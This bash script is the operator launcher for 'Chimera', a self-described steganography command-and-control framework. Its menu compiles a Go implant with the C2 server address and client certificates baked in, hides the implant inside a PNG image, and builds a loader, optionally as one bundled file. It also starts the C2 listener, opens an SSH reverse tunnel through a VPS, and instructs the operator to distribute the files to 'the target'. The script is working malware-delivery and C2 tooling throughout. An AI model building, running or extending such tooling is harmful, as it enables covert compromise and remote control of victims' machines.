#!/bin/bash


RED='\033[0;31m'
GREEN='\033[0;32m'
BLUE='\033[0;34m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
GRAY='\033[0;90m'
NC='\033[0m' 

TUNNEL_PID=""

BANNER="
${RED}
   ██████╗██╗  ██╗██╗███╗   ███╗███████╗██████╗  █████╗
  ██╔════╝██║  ██║██║████╗ ████║██╔════╝██╔══██╗██╔══██╗
  ██║     ███████║██║██╔████╔██║█████╗  ██████╔╝███████║
  ██║     ██╔══██║██║██║╚██╔╝██║██╔══╝  ██╔══██╗██╔══██║
  ╚██████╗██║  ██║██║██║ ╚═╝ ██║███████╗██║  ██║██║  ██║
   ╚═════╝╚═╝  ╚═╝╚═╝╚═╝     ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝
${NC}
${CYAN}    Steganography C2 Framework${NC}  ${GRAY}v2.0${NC}
"

function show_banner() {
    clear
    echo -e "$BANNER"
    echo -e "${GRAY}─────────────────────────────────────────────────────${NC}"

    
    local server_status="${RED}○ Stopped${NC}"
    if pgrep -f "start_server.py" > /dev/null 2>&1; then
        server_status="${GREEN}● Running${NC}"
    fi

    local tunnel_status="${RED}○ Inactive${NC}"
    if [[ -n "$TUNNEL_PID" ]] && kill -0 "$TUNNEL_PID" 2>/dev/null; then
        tunnel_status="${GREEN}● Active${NC}"
    fi

    echo -e "  Listener: ${server_status}    Tunnel: ${tunnel_status}"
    echo -e "${GRAY}─────────────────────────────────────────────────────${NC}"
    echo ""
}

function generate_payload() {
    echo -e "\n${BLUE}[*] Payload Generation Wizard${NC}"

    
    echo ""
    echo -e "${CYAN}  ┌── Network Configuration ──────────────────────┐${NC}"
    echo -n "  │  LHOST (Listener IP) [127.0.0.1]: "
    read -r lhost
    lhost=${lhost:-127.0.0.1}

    echo -n "  │  LPORT (Listener Port) [8443]: "
    read -r lport
    lport=${lport:-8443}

    echo -n "  │  Agent ID (blank=random): "
    read -r agent_id

    read -p "  │  Output Basename [chimera]: " basename
    basename=${basename:-chimera}
    echo -e "${CYAN}  └─────────────────────────────────────────────────┘${NC}"

    
    echo ""
    echo -e "${YELLOW}  Is this payload for external (non-localhost) access? ${NC}"
    read -p "  [y/N]: " external_access

    if [[ "$external_access" == "y" || "$external_access" == "Y" ]]; then
        echo -e "\n${YELLOW}  [!] For external access, the server certificate must include"
        echo -e "      the remote domain/IP in its SAN field.${NC}"
        echo ""
        echo -n "  Enter tunnel/remote domain or IP (e.g. my-vps.com): "
        read -r tunnel_host
        if [[ -n "$tunnel_host" ]]; then
            lhost="$tunnel_host"

            echo -e "\n${BLUE}  [*] Regenerating server cert with SAN for: $tunnel_host${NC}"
            
            if [[ "$tunnel_host" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
                EXTRA_SAN="IP:${tunnel_host}"
            else
                EXTRA_SAN="DNS:${tunnel_host}"
            fi
            bash generate_certs.sh --san "$EXTRA_SAN" --force-server "dummy_cn"
            echo ""
        fi
    fi

    echo -e "\n${YELLOW}  ╔══ Configuration Summary ═══════════════════════╗${NC}"
    echo -e "  ${GRAY}║${NC}  LHOST:    ${GREEN}$lhost${NC}"
    echo -e "  ${GRAY}║${NC}  LPORT:    ${GREEN}$lport${NC}"
    echo -e "  ${GRAY}║${NC}  ID:       ${GREEN}${agent_id:-<RANDOM>}${NC}"
    echo -e "  ${GRAY}║${NC}  Basename: ${GREEN}$basename${NC}"
    echo -e "  ${YELLOW}╚═══════════════════════════════════════════════════╝${NC}"

    read -p "  Proceed? [Y/n] " confirm
    if [[ $confirm == "n" || $confirm == "N" ]]; then
        return
    fi

    
    FINAL_ID=${agent_id:-$(cat /dev/urandom | tr -dc 'a-z0-9' | fold -w 8 | head -n 1)}
    agent_id=$FINAL_ID

    echo -e "\n${BLUE}  [*] Generating certificate for ID: $agent_id...${NC}"
    bash generate_certs.sh "$agent_id"

    echo -e "${BLUE}  [*] Preparing Agent Payload...${NC}"
    
    CA_CONTENT=$(base64 -w 0 certs/ca.crt)
    CERT_CONTENT=$(base64 -w 0 certs/client.crt)
    KEY_CONTENT=$(base64 -w 0 certs/client.key)

    SERVER_URL="https://${lhost}:${lport}"

    LDFLAGS="-s -w"
    LDFLAGS+=" -X chimera-agent/config.CompiledServerURL=${SERVER_URL}"
    if [[ ! -z "$agent_id" ]]; then
        LDFLAGS+=" -X chimera-agent/config.CompiledAgentID=${agent_id}"
    fi
    LDFLAGS+=" -X chimera-agent/config.CompiledCACert=${CA_CONTENT}"
    LDFLAGS+=" -X chimera-agent/config.CompiledCert=${CERT_CONTENT}"
    LDFLAGS+=" -X chimera-agent/config.CompiledKey=${KEY_CONTENT}"

    
    AGENT_BIN="bin/agent_payload.bin"
    BUILDER_BIN="bin/stego_builder"
    LOADER_BIN="${basename}_loader"
    CARRIER_IMG="assets/carrier.png"
    OUTPUT_IMG="${basename}.png"

    mkdir -p bin
    ROOT_DIR=$(pwd)

    echo -e "${BLUE}  [*] 1/3 Compiling Raw Agent...${NC}"
    (cd agent && go build -ldflags "$LDFLAGS" -o "$ROOT_DIR/$AGENT_BIN" .)
    if [[ $? -ne 0 ]]; then echo -e "${RED}  [-] Agent build failed.${NC}"; return; fi

    echo -e "${BLUE}  [*] 2/3 Compiling Stego Tools...${NC}"
    if ! (cd agent && go build -o "$ROOT_DIR/$BUILDER_BIN" ./cmd/builder/main.go); then
        echo -e "${RED}  [-] Builder compilation failed.${NC}"
        return
    fi

    if ! (cd agent && go build -ldflags "-s -w" -o "$ROOT_DIR/$LOADER_BIN" ./cmd/loader/main.go); then
        echo -e "${RED}  [-] Loader compilation failed.${NC}"
        return
    fi

    if [[ ! -f "$LOADER_BIN" ]]; then
         echo -e "${RED}  [-] Loader binary not found at $LOADER_BIN after build.${NC}"
         return
    fi

    if [[ ! -f "$CARRIER_IMG" ]]; then
        echo -e "${YELLOW}  [!] assets/carrier.png not found. Creating a dummy one...${NC}"
        if command -v convert &> /dev/null; then
             convert -size 100x100 xc:white "$CARRIER_IMG"
             echo -e "${GREEN}  [+] Created dummy carrier.${NC}"
        else
            echo -e "${RED}  [-] Carrier image not found and 'convert' tool missing.${NC}"
            return
        fi
    fi

    echo -e "${BLUE}  [*] 3/3 Embedding Payload into Image...${NC}"
    ./"$BUILDER_BIN" -carrier "$CARRIER_IMG" -payload "$AGENT_BIN" -out "$OUTPUT_IMG"
    if [[ $? -ne 0 ]]; then echo -e "${RED}  [-] Stego embedding failed.${NC}"; return; fi

    
    echo -e "\n${YELLOW}  Single-File Mode (Optional)${NC}"
    echo -e "  Do you want to bind the payload into the loader? (One file to deploy)"
    read -p "  [y/N]: " bind_payload

    if [[ "$bind_payload" == "y" || "$bind_payload" == "Y" ]]; then
        echo -e "${BLUE}  [*] Binding payload into loader...${NC}"
        cp "$OUTPUT_IMG" agent/cmd/loader/embedded.png
        BIND_MODE=true
    else
        
        
         if command -v convert &> /dev/null; then
             convert -size 1x1 xc:white agent/cmd/loader/embedded.png
         else
             
             
             cp "$CARRIER_IMG" agent/cmd/loader/embedded.png
         fi
        BIND_MODE=false
    fi

    echo -e "${BLUE}  [*] Compiling Loader...${NC}"
    if ! (cd agent && go build -ldflags "-s -w" -o "$ROOT_DIR/$LOADER_BIN" ./cmd/loader/main.go); then
        echo -e "${RED}  [-] Loader compilation failed.${NC}"
        
        if [[ "$BIND_MODE" == true ]]; then convert -size 1x1 xc:white agent/cmd/loader/embedded.png 2>/dev/null; fi
        return
    fi
    
    
    if [[ "$BIND_MODE" == true ]]; then
        echo -e "${GRAY}  [debug] Restoring clean embedded.png placeholder...${NC}"
        if command -v convert &> /dev/null; then
             convert -size 1x1 xc:white agent/cmd/loader/embedded.png
        else
             cp "$CARRIER_IMG" agent/cmd/loader/embedded.png 2>/dev/null
        fi
    fi

    if [[ ! -f "$LOADER_BIN" ]]; then
         echo -e "${RED}  [-] Loader binary not found at $LOADER_BIN after build.${NC}"
         return
    fi

    echo -e "\n${GREEN}  ╔══ Payload Generated Successfully ═══════════════╗${NC}"

    if [[ -f "$ROOT_DIR/$LOADER_BIN" ]]; then
        echo -e "  ${GRAY}║${NC}  Loader: ${GREEN}${LOADER_BIN}${NC}"
    else
        echo -e "  ${GRAY}║${NC}  Loader: ${RED}FAILED${NC}"
    fi

    if [[ "$BIND_MODE" == false ]]; then
        if [[ -f "$ROOT_DIR/$OUTPUT_IMG" ]]; then
            echo -e "  ${GRAY}║${NC}  Image:  ${GREEN}${OUTPUT_IMG}${NC}"
        else
            echo -e "  ${GRAY}║${NC}  Image:  ${RED}FAILED${NC}"
        fi
        echo -e "  ${GRAY}║${NC}  Mode:   ${CYAN}Split (Two Files)${NC}"
    else
        echo -e "  ${GRAY}║${NC}  Mode:   ${CYAN}Bound (Single File)${NC}"
    fi

    echo -e "  ${GRAY}║${NC}  Server: ${CYAN}${SERVER_URL}${NC}"
    echo -e "  ${GREEN}╚═══════════════════════════════════════════════════╝${NC}"

    echo -e "\n${YELLOW}  [!] Distribute BOTH files to the target.${NC}"

    
    rm -f "$AGENT_BIN" "$BUILDER_BIN"

    read -p "  Press Enter to return..."
}

function start_listener() {
    echo -e "\n${BLUE}  [*] Starting C2 Listener...${NC}"

    
    if pgrep -f "start_server.py" > /dev/null; then
        echo -e "${YELLOW}  [!] Server is already running.${NC}"
        read -p "  Restart? [y/N] " restart
        if [[ $restart == "y" || $restart == "Y" ]]; then
            pkill -f "start_server.py"
            sleep 1
        else
            return
        fi
    fi

    nohup bash start_server.sh > server.log 2>&1 &
    WRAPPER_PID=$!
    echo -e "${GREEN}  [+] Server startup initiated...${NC}"
    echo -e "  Logs → server.log"
    
    # Wait loop to check for success/failure in logs
    for i in {1..5}; do
        if grep -q "C2 server listening" server.log; then
            SERVER_PID=$(pgrep -f "start_server.py")
            echo -e "${GREEN}  [+] Server is running (PID: $SERVER_PID).${NC}"
            read -p "  Press Enter to return to menu..."
            return
        elif grep -q "Traceback" server.log || grep -q "Error" server.log; then
             echo -e "${RED}  [-] Server failed to start. Check server.log:${NC}"
             tail -n 10 server.log
             read -p "  Press Enter to return to menu..."
             return
        fi
        sleep 1
    done

    # Fallback check
    if pgrep -f "start_server.py" > /dev/null; then
        SERVER_PID=$(pgrep -f "start_server.py")
        echo -e "${GREEN}  [+] Server is running (PID: $SERVER_PID).${NC}"
    else
        echo -e "${RED}  [-] Server startup timed out or failed.${NC}"
        tail -n 5 server.log
    fi

    read -p "  Press Enter to return to menu..."
}

function stop_listener() {
    echo -e "\n${BLUE}  [*] Stopping C2 Listener...${NC}"
    if pgrep -f "start_server.py" > /dev/null; then
        pkill -f "start_server.py"
        echo -e "${GREEN}  [+] Server stopped.${NC}"
    else
        echo -e "${YELLOW}  [!] Server is not running.${NC}"
    fi
    sleep 1
}

function setup_tunnel() {
    echo -e "\n${BLUE}  ╔══ SSH Reverse Tunnel Setup ══════════════════════╗${NC}"
    echo -e "  ${GRAY}║${NC}  This forwards a remote port to your local listener."
    echo -e "  ${GRAY}║${NC}  Requires SSH access to a VPS/remote server."
    echo -e "  ${BLUE}  ╚═══════════════════════════════════════════════════╝${NC}"

    
    if [[ -n "$TUNNEL_PID" ]] && kill -0 "$TUNNEL_PID" 2>/dev/null; then
        echo -e "\n${YELLOW}  [!] Tunnel already active (PID: $TUNNEL_PID)${NC}"
        read -p "  Kill and create new tunnel? [y/N] " kill_tunnel
        if [[ "$kill_tunnel" == "y" || "$kill_tunnel" == "Y" ]]; then
            kill "$TUNNEL_PID" 2>/dev/null
            TUNNEL_PID=""
            sleep 1
        else
            read -p "  Press Enter to return..."
            return
        fi
    fi

    echo ""
    echo -n "  Remote SSH target (user@host): "
    read -r ssh_target
    if [[ -z "$ssh_target" ]]; then
        echo -e "${RED}  [-] SSH target required.${NC}"
        read -p "  Press Enter to return..."
        return
    fi

    echo -n "  Remote port to expose [8443]: "
    read -r remote_port
    remote_port=${remote_port:-8443}

    echo -n "  Local port (listener) [8443]: "
    read -r local_port
    local_port=${local_port:-8443}

    echo -n "  SSH port [22]: "
    read -r ssh_port
    ssh_port=${ssh_port:-22}

    echo -e "\n${BLUE}  [*] Starting tunnel: ${ssh_target}:${remote_port} → localhost:${local_port}${NC}"
    echo -e "${GRAY}      ssh -R ${remote_port}:127.0.0.1:${local_port} ${ssh_target} -p ${ssh_port} -N${NC}"

    ssh -R "${remote_port}:127.0.0.1:${local_port}" "$ssh_target" -p "$ssh_port" -N -o ServerAliveInterval=60 -o ServerAliveCountMax=3 &
    TUNNEL_PID=$!
    sleep 2

    if kill -0 "$TUNNEL_PID" 2>/dev/null; then
        echo -e "${GREEN}  [+] Tunnel active! (PID: $TUNNEL_PID)${NC}"
        echo -e "${YELLOW}  [!] Remember to generate payloads with the VPS IP/domain as LHOST.${NC}"
    else
        echo -e "${RED}  [-] Tunnel failed to start. Check SSH credentials.${NC}"
        TUNNEL_PID=""
    fi

    read -p "  Press Enter to return to menu..."
}

function open_console() {
    echo -e "\n${BLUE}  [*] Launching Chimera Console...${NC}\n"
    PYTHONPATH=server ./.venv/bin/python3 console.py
}

function cleanup_exit() {
    echo -e "\n${BLUE}  [*] Cleaning up...${NC}"

    
    if pgrep -f "start_server.py" > /dev/null 2>&1; then
        echo -e "  Stopping server..."
        pkill -f "start_server.py"
    fi

    
    if [[ -n "$TUNNEL_PID" ]] && kill -0 "$TUNNEL_PID" 2>/dev/null; then
        echo -e "  Stopping tunnel (PID: $TUNNEL_PID)..."
        kill "$TUNNEL_PID" 2>/dev/null
    fi

    echo -e "${GREEN}  [+] All processes stopped. Bye!${NC}"
    exit 0
}



function reset_database() {
    echo -e "\n${RED}  ╔══ DANGER ZONE ═══════════════════════════════════╗${NC}"
    echo -e "  ${GRAY}║${NC}  This will DELETE ALL AGENTS and TASKS."
    echo -e "  ${GRAY}║${NC}  Active connections will be dropped."
    echo -e "  ${RED}╚═══════════════════════════════════════════════════╝${NC}"
    echo ""
    read -p "  Are you absolutely sure? [type 'YES' to confirm]: " confirm
    
    if [[ "$confirm" == "YES" ]]; then
        echo -e "\n${BLUE}  [*] Resetting database...${NC}"
        PYTHONPATH=server ./.venv/bin/python3 server/reset_db.py
        echo -e "${GREEN}  [+] Database reset complete.${NC}"
    else
        echo -e "\n${YELLOW}  [!] Operation cancelled.${NC}"
    fi
    
    read -p "  Press Enter to return..."
}

while true; do
    show_banner
    echo -e "  ${CYAN}1.${NC} Generate Payload (Stego Photo)"
    echo -e "  ${CYAN}2.${NC} Start Listener"
    echo -e "  ${CYAN}3.${NC} Stop Listener"
    echo -e "  ${CYAN}4.${NC} Connect to Console"
    echo -e "  ${CYAN}5.${NC} Setup SSH Tunnel"
    echo -e "  ${CYAN}6.${NC} Stop All & Exit"
    echo -e "  ${RED}7. Reset Database${NC}"
    echo ""
    read -r -p "  Select option: " choice || break
    if [[ -z "$choice" ]]; then continue; fi

    case $choice in
        1)
            generate_payload
            ;;
        2)
            start_listener
            ;;
        3)
            stop_listener
            ;;
        4)
            open_console
            ;;
        5)
            setup_tunnel
            ;;
        6)
            cleanup_exit
            ;;
        7)
            reset_database
            ;;
        *)
            echo -e "  ${RED}Invalid option.${NC}"
            sleep 1
            ;;
    esac
done
